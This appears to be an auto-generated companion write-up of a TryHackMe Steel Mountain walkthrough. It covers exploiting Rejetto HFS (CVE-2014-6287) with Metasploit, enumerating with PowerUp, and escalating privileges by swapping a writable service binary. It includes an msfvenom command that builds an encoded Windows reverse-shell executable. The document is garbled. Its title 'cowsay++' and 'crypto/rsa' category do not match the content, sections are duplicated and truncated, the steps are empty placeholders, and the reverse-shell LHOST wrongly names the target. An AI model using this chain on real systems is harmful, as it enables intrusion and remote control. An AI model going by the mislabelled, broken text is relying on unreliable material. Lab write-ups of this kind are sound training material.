# cowsay++

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C91BC56D4D9E5A66`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Steel Mountain.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Steel%20Mountain.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

In this room you will enumerate a Windows machine, gain initial access with Metasploit, use Powershell to further enumerate the machine and escalate your privileges to Administrator. If you don't have the right security tools and environment, deploy your own Kali Linux machine and control it in your browser, with our Kali Room. Please note that this machine does not respond to ping (ICMP) and may take a few minutes to boot up. ┌──(kali㉿kali)-[~/Downloads/steel_mountain] └─$ ls BillHarper.png HVTz2Ca.png ┌──(kali㉿kali)-[~/Downloads/steel_mountain] └─$ rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. ' -'-----'----' -' ----' ---' -' -'-' -' The Modern Day Port Scanner. : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : 😵 https://admin.tryhackme.com [~] The config file is expected to be at "/home/kali/.rustscan.t

## Concept

In this room you will enumerate a Windows machine, gain initial access with Metasploit, use Powershell to further enumerate the machine and escalate your privileges to Administrator. If you don't have the right security tools and environment, deploy your own Kali Linux machine and control it in your browser, with our Kali Room. Please note that this machine does not respond to ping (ICMP) and may take a few minutes to boot up. ┌──(kali㉿kali)-[~/Downloads/steel_mountain] └─$ ls BillHarper.png HVTz2Ca.png ┌──(kali㉿kali)-[~/Downloads/steel_mountain] └─$ rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. ' -'-----'----' -' ----' ---' -' -'-' -' The Modern Day Port Scanner. : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : 😵 https://admin.tryhackme.com [~] The config file is expected to be at "/home/kali/.rustscan.t

## Objective

Reproduce the documented solution for cowsay++ and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, wget, netcat, file, radare2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Who is the employee of the month? (Reverse image search)
*Bill Harper*  

###  Initial Access 

Now you have deployed the machine, lets get an initial shell!

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
Scan the machine with nmap. What is the other port running a web server on? *8080*

Take a look at the other web server. What file server is running? *Rejetto Http File Server* (after pressing Server information
HttpFileServer 2.3
Server time: 8/25/2022 10:45:07 AM
Server uptime: 00:11:39  so the url is http://www.rejetto.com/hfs/ and hfs means Http File Server)

What is the CVE number to exploit this file server? *2014-6287 * (explot-db  -> https://www.exploit-db.com/exploits/39161)

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Use Metasploit to get an initial shell. What is the user flag? *<REDACTED_HASH>*

###  Privilege Escalation 

Now that you have an initial shell on this Windows machine as Bill, we can further enumerate the machine and escalate our privileges to root!
Answer the questions below

To enumerate this machine, we will use a powershell script called PowerUp, that's purpose is to evaluate a Windows machine and determine any abnormalities - "PowerUp aims to be a clearinghouse of common Windows privilege escalation vectors that rely on misconfigurations."

You can download the script [here](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1). Now you can use the upload command in Metasploit to upload the script

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** To execute this using Meterpreter, I will type load powershell into meterpreter. Then I will enter powershell by entering powershell_shell:

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** Take close attention to the CanRestart option that is set to true. What is the name of the service which shows up as an unquoted service path vulnerability? *AdvancedSystemCareService9*

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
The CanRestart option being true, allows us to restart a service on the system, the directory to the application is also write-able. This means we can replace the legitimate application with our malicious one, restart the service, which will run our infected program!
Use msfvenom to generate a reverse shell as an Windows executable.
msfvenom -p windows/shell_reverse_tcp LHOST={target_ip} LPORT=4443 -e x86/shikata_ga_nai -f exe-service -o Advanced.exe
Upload your binary and replace the legitimate one. Then restart the program to get a shell as root.
Note: The service showed up as being unquoted (and could be exploited using this technique), however, in this case we have exploited weak file permissions on the service files instead. *No answer needed*

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Steel Mountain.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Steel%20Mountain.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
